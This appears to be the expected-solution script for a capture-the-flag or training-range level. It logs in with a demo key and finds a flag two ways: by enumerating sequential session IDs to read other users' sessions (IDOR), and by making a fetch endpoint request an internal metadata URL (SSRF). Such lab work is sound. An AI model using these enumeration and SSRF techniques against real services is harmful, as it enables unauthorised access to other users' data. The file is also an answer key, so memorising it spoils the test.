"""l06 预期解法：登录 → 自己的会话 → 用量落差 → 枚举越权（另测 SSRF 这条路）。"""
from __future__ import annotations

import json
import re
import urllib.error
import urllib.request

FLAG_RX = re.compile(r"DSEC\{[a-z0-9]+-[0-9a-f]+\}")


def _req(method: str, url: str, data=None, headers=None, timeout: float = 15.0):
    body = None
    h = {"User-Agent": "range-selftest/1.0"}
    if data is not None:
        body = json.dumps(data).encode()
        h["Content-Type"] = "application/json"
    h.update(headers or {})
    req = urllib.request.Request(url, data=body, method=method, headers=h)
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def _jget(method: str, url: str, data=None, headers=None):
    st, text = _req(method, url, data, headers)
    try:
        return st, json.loads(text)
    except Exception:
        return st, {"_raw": text}


def solve(level, ctx, svcs):
    port = next(s["port"] for s in svcs if s["name"] == "api")
    base = f"http://127.0.0.1:{port}"

    # CP1 · 用任务书里给的演示 Key 登录，读自己的会话
    st, login = _jget("POST", f"{base}/v1/auth/login", {"api_key": "sk-acme-demo-7f3c1a"})
    token = (login or {}).get("token")
    if not token:
        raise RuntimeError(f"登录失败：{login}")
    auth = {"Authorization": f"Bearer {token}"}
    st, mine = _jget("GET", f"{base}/v1/sessions", headers=auth)
    if st != 200 or not mine.get("sessions"):
        raise RuntimeError(f"会话列表异常：{mine}")
    own = {s["id"] for s in mine["sessions"]}

    # CP2 · 用量统计：总数 > 可见数
    st, usage = _jget("GET", f"{base}/v1/usage", headers=auth)
    if usage.get("sessions_total", 0) <= usage.get("sessions_visible", 0):
        raise RuntimeError(f"用量统计没有暴露落差：{usage}")

    # CP3-a · 按编号枚举，读不属于自己的会话（IDOR）
    flag = ""
    for n in range(1000, 1030):
        sid = f"s-{n}"
        if sid in own:
            continue
        st, data = _jget("GET", f"{base}/v1/sessions/{sid}", headers=auth)
        if st != 200:
            continue
        m = FLAG_RX.search(json.dumps(data, ensure_ascii=False))
        if m:
            flag = m.group(0)
            break

    # CP3-b · 另一条路：让服务端替我们访问内部元数据端点（SSRF）
    st, fetched = _jget("POST", f"{base}/v1/fetch",
                        {"url": f"{base}/_internal/metadata"}, headers=auth)
    body = (fetched or {}).get("body") or ""
    m2 = FLAG_RX.search(body)
    if not flag and m2:
        flag = m2.group(0)

    if not flag:
        raise RuntimeError(f"两条路都没有拿到凭证：{json.dumps(fetched, ensure_ascii=False)[:200]}")
    return flag
